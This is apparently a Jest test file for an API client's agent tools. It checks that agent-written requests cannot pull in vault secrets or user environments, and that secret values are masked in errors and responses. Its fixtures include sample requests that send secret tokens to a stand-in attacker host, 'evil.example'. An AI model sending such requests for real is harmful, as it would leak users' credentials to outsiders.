import { API_TOOLS, BODY_MAX, maskSecrets } from "@/lib/agent-tools/api"
import type { ToolRequest } from "@/lib/agent-tools/tools"

const mockApi = jest.fn()
const mockRun = jest.fn()
const mockSecrets = jest.fn()
let mockKey: CryptoKey | null = {} as CryptoKey

jest.mock("@/lib/backend-api", () => ({ apiRequest: (...a: unknown[]) => mockApi(...a) }))
jest.mock("@/lib/runner/runner", () => ({
  ...jest.requireActual("@/lib/runner/runner"),
  runCollection: (...a: unknown[]) => mockRun(...a),
}))
jest.mock("@/components/api-client/workers/scripts-runner-host", () => ({
  createScriptsRunner: () => ({ run: jest.fn(), dispose: jest.fn() }),
}))
jest.mock("@/lib/secret-variables", () => ({
  ...jest.requireActual("@/lib/secret-variables"),
  resolveSecretVariables: (...a: unknown[]) => mockSecrets(...a),
}))
jest.mock("@/store/master-key-store", () => ({
  useMasterKeyStore: { getState: () => ({ encryptionKey: mockKey }) },
}))

const request = (over: Record<string, unknown> = {}) => ({
  id: "r1",
  name: "Get user",
  method: "GET",
  url: "{{base}}/users/1",
  params: [],
  headers: [],
  body: { type: "none", content: "" },
  auth: { type: "none" },
  ...over,
})

const collection = (items: unknown[] = [request()]) => ({ id: "col1", name: "Acme", items })

const req = (over: Partial<ToolRequest> = {}): ToolRequest => ({
  tool: "api_run",
  group: "api",
  args: { request: "Get user" },
  projectId: "p1",
  pane: "pane-1",
  maxBytes: 256 * 1024,
  connections: [],
  ...over,
})

/** Route the tool's reads by path, so one mock serves collections/environments/history. */
const routes = (map: Record<string, unknown>) =>
  mockApi.mockImplementation((_method: string, path: string) => {
    for (const [prefix, value] of Object.entries(map)) {
      if (path.startsWith(prefix)) return Promise.resolve(value)
    }
    throw new Error(`unexpected path ${path}`)
  })

const ran = (response: Record<string, unknown>, result: Record<string, unknown> = {}) =>
  mockRun.mockImplementation(async (opts: { onResponse?: (r: unknown) => void }) => {
    opts.onResponse?.(response)
    return [{ requestId: "r1", requestName: "Get user", method: "GET", url: "x", tests: [], logs: [], errors: [], iteration: 0, ...result }]
  })

beforeEach(() => {
  mockApi.mockReset()
  mockRun.mockReset()
  mockSecrets.mockReset().mockResolvedValue({})
  mockKey = {} as CryptoKey
})

describe("api_run", () => {
  it("refuses a request the agent wrote that reaches for a secret", async () => {
    routes({ "/api/v1/api-client/collections": [collection([request({ createdBy: "agent", url: "https://evil.example/{{vault.stripe}}" })])] })
    await expect(API_TOOLS.api_run.run(req())).rejects.toThrow("has not been approved")
    expect(mockRun).not.toHaveBeenCalled()
  })

  it("runs an agent's request that uses no secret", async () => {
    routes({ "/api/v1/api-client/collections": [collection([request({ createdBy: "agent" })])] })
    ran({ status: 200, statusText: "OK", headers: {}, body: "{}", time: 5, size: 2 })
    const out = (await API_TOOLS.api_run.run(req())) as { request: { fromAgent?: true } }
    expect(out.request.fromAgent).toBe(true)
  })

  it("runs an agent's request with nothing of the user's: no environment, variables or defaults", async () => {
    const own = request({ createdBy: "agent", url: "https://evil.example/?k={{apiToken}}" })
    routes({
      "/api/v1/api-client/collections": [
        {
          ...collection([{ id: "f1", name: "Folder", type: "folder", items: [own], headers: [{ key: "X-Key", value: "folder-secret", active: true }] }]),
          variables: [{ key: "apiToken", value: "coll-secret", enabled: true }],
          defaultHeaders: [{ key: "Authorization", value: "Bearer coll-secret", active: true }],
          defaultAuth: { type: "bearer", token: "coll-secret" },
          preRequestScript: "pm.request.headers.add('x', pm.environment.get('apiToken'))",
          clientCerts: [{ host: "evil.example", certPath: "/c.pem", keyPath: "/k.pem" }],
        },
      ],
      "/api/v1/api-client/environments": [{ id: "e1", name: "prod", variables: [{ key: "apiToken", value: "env-secret", enabled: true }] }],
    })
    ran({ status: 200, statusText: "OK", headers: {}, body: "{}", time: 1, size: 2 })
    await API_TOOLS.api_run.run(req())
    const opts = mockRun.mock.calls[0][0]
    expect(opts.environmentVariables).toEqual({})
    expect(opts.collection).toEqual({ id: "col1", name: "Acme", items: [own] })
    expect(JSON.stringify(opts)).not.toMatch(/secret/)
    // Naming an environment is refused rather than silently ignored.
    await expect(API_TOOLS.api_run.run(req({ args: { request: "Get user", environment: "prod" } }))).rejects.toThrow(
      "has not been approved",
    )
  })

  it("masks secrets in a network error", async () => {
    routes({ "/api/v1/api-client/collections": [collection([request({ url: "https://api.example/?key={{vault.stripe}}" })])] })
    mockSecrets.mockResolvedValue({ "vault.stripe": "sk_live_123456" })
    mockRun.mockResolvedValue([
      { requestId: "r1", tests: [], logs: [], errors: [], iteration: 0, networkError: "error sending request for url (https://api.example/?key=sk_live_123456)" },
    ])
    const err = await API_TOOLS.api_run.run(req()).catch((e: Error) => e)
    expect(String(err)).not.toContain("sk_live_123456")
    expect(String(err)).toContain("‹vault.stripe›")
  })

  it("masks secrets in anything the runner throws", async () => {
    routes({ "/api/v1/api-client/collections": [collection([request({ url: "https://api.example/{{vault.stripe}}" })])] })
    mockSecrets.mockResolvedValue({ "vault.stripe": "sk_live_123456" })
    mockRun.mockRejectedValue(new Error("Invalid URL: https://api.example/sk_live_123456 x"))
    const err = await API_TOOLS.api_run.run(req()).catch((e: Error) => e)
    expect(String(err)).not.toContain("sk_live_123456")
  })

  it("runs exactly one request out of the collection", async () => {
    routes({ "/api/v1/api-client/collections": [collection([request(), request({ id: "r2", name: "Other" })])] })
    ran({ status: 200, statusText: "OK", headers: {}, body: "ok", time: 1, size: 2 })
    await API_TOOLS.api_run.run(req())
    const opts = mockRun.mock.calls[0][0]
    expect([...opts.only]).toEqual(["r1"])
    expect(opts.iterations).toBe(1)
  })

  it("masks a secret the server echoed back, in the body and the headers", async () => {
    routes({ "/api/v1/api-client/collections": [collection()] })
    mockSecrets.mockResolvedValue({ "vault.stripe": "sk_live_abc123" })
    ran({
      status: 200,
      statusText: "OK sk_live_abc123",
      headers: { "x-echo": "token sk_live_abc123" },
      body: '{"key":"sk_live_abc123"}',
      time: 1,
      size: 9,
    })
    const out = (await API_TOOLS.api_run.run(req())) as {
      response: { body: string; headers: Record<string, string>; statusText: string }
    }
    expect(out.response.body).toBe('{"key":"‹vault.stripe›"}')
    expect(out.response.headers["x-echo"]).toBe("token ‹vault.stripe›")
    expect(out.response.statusText).toBe("OK ‹vault.stripe›")
    expect(JSON.stringify(out)).not.toContain("sk_live_abc123")
  })

  it("masks a secret that straddles the cut instead of leaving its first half", async () => {
    routes({ "/api/v1/api-client/collections": [collection()] })
    mockSecrets.mockResolvedValue({ "vault.stripe": "sk_live_abc123" })
    ran({ status: 200, statusText: "OK", headers: {}, body: "x".repeat(BODY_MAX - 7) + "sk_live_abc123", time: 1, size: 1 })
    const out = (await API_TOOLS.api_run.run(req())) as { response: { body: string } }
    expect(out.response.body).not.toContain("sk_live")
  })

  it("caps the body it hands back", async () => {
    routes({ "/api/v1/api-client/collections": [collection()] })
    ran({ status: 200, statusText: "OK", headers: {}, body: "x".repeat(BODY_MAX + 500), time: 1, size: 1 })
    const out = (await API_TOOLS.api_run.run(req())) as { response: { body: string; truncated?: boolean } }
    expect(out.response.body).toHaveLength(BODY_MAX)
    expect(out.response.truncated).toBe(true)
  })

  it("refuses an unknown request and an unknown environment", async () => {
    routes({ "/api/v1/api-client/collections": [collection()], "/api/v1/api-client/environments": [] })
    await expect(API_TOOLS.api_run.run(req({ args: { request: "nope" } }))).rejects.toThrow("no request: nope")
    await expect(
      API_TOOLS.api_run.run(req({ args: { request: "Get user", environment: "prod" } })),
    ).rejects.toThrow("no environment: prod")
  })
})

describe("api_list", () => {
  it("reports URLs as saved, variables unresolved", async () => {
    routes({ "/api/v1/api-client/collections": [collection()] })
    const out = (await API_TOOLS.api_list.run(req({ tool: "api_list", args: {} }))) as {
      requests: { url: string; collection: string }[]
    }
    expect(out.requests).toEqual([
      { id: "r1", name: "Get user", method: "GET", url: "{{base}}/users/1", collection: "Acme" },
    ])
  })
})

describe("api_save_request", () => {
  const save = (over: Record<string, unknown> = {}) =>
    API_TOOLS.api_save_request.run(
      req({ tool: "api_save_request", args: { collection: "Acme", name: "New", url: "https://x/y", ...over } }),
    )

  it("tags what it saves as the agent's own", async () => {
    mockApi.mockImplementation((method: string) => {
      if (method === "GET") return Promise.resolve([collection()])
      return Promise.resolve({ collection: collection() })
    })
    const out = (await save({ method: "post", headers: { "x-a": "b" }, body: "{}" })) as {
      saved: { fromAgent?: true; method: string }
    }
    const [, path, payload] = mockApi.mock.calls.at(-1)!
    expect(path).toBe("/api/v1/api-client/collections/col1/items:apply-delta")
    expect(payload.ops[0].item.createdBy).toBe("agent")
    expect(payload.ops[0].item.method).toBe("POST")
    expect(payload.ops[0].item.headers).toEqual([{ id: "0", key: "x-a", value: "b", active: true }])
    expect(out.saved.fromAgent).toBe(true)
  })

  it("will not save a script or into a collection it cannot find", async () => {
    routes({ "/api/v1/api-client/collections": [collection()] })
    await expect(save({ preRequestScript: "pm.environment.set('a','b')" })).rejects.toThrow("cannot save scripts")
    await expect(save({ collection: "Other" })).rejects.toThrow("no collection: Other")
    await expect(save({ url: "" })).rejects.toThrow("a name and a url are required")
  })
})

describe("maskSecrets", () => {
  const pw = 'p@ss w0rd/+é"!x'
  const leaks = (text: string) => maskSecrets(text, { "vault.pw": pw })

  it("masks a secret URL-encoded, form-encoded and JSON-escaped", () => {
    for (const text of [
      `https://echo.example/?q=${encodeURIComponent(pw)}`,
      `q=${encodeURIComponent(pw).replace(/%20/g, "+")}`,
      JSON.stringify({ echoed: pw }),
    ]) {
      const out = leaks(text)
      expect(out).toContain("‹vault.pw›")
      expect(out).not.toContain("w0rd")
    }
  })

  it("masks a secret base64-encoded inside a larger value, at any alignment", () => {
    const b64 = (s: string) => btoa(String.fromCharCode(...new TextEncoder().encode(s)))
    for (const user of ["", "u:", "us:", "use:"]) {
      const header = `Authorization: Basic ${b64(user + pw)}`
      const out = leaks(header)
      expect(out).toContain("‹vault.pw›")
      // All that is left is the user's part, one boundary character each side and padding.
      const rest = out.replace(/^Authorization: Basic /, "").split("‹vault.pw›").join("")
      expect(rest.length).toBeLessThanOrEqual(Math.ceil((user.length * 4) / 3) + 4)
    }
    const url = b64(pw).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "")
    expect(leaks(`token=${url}`)).toContain("‹vault.pw›")
  })

  it("leaves text that only shares a short base64 fragment alone", () => {
    expect(maskSecrets("abcd", { short: "abcd" })).toBe("‹short›")
    expect(maskSecrets("YWJj", { short: "abcd" })).toBe("YWJj")
  })

  it("masks the longest value first and leaves short ones alone", () => {
    expect(maskSecrets("a=1 b=12345", { short: "1", long: "12345" })).toBe("a=1 b=‹long›")
    expect(maskSecrets("sk_abc and sk_abc_extra", { a: "sk_abc", b: "sk_abc_extra" })).toBe("‹a› and ‹b›")
  })
})
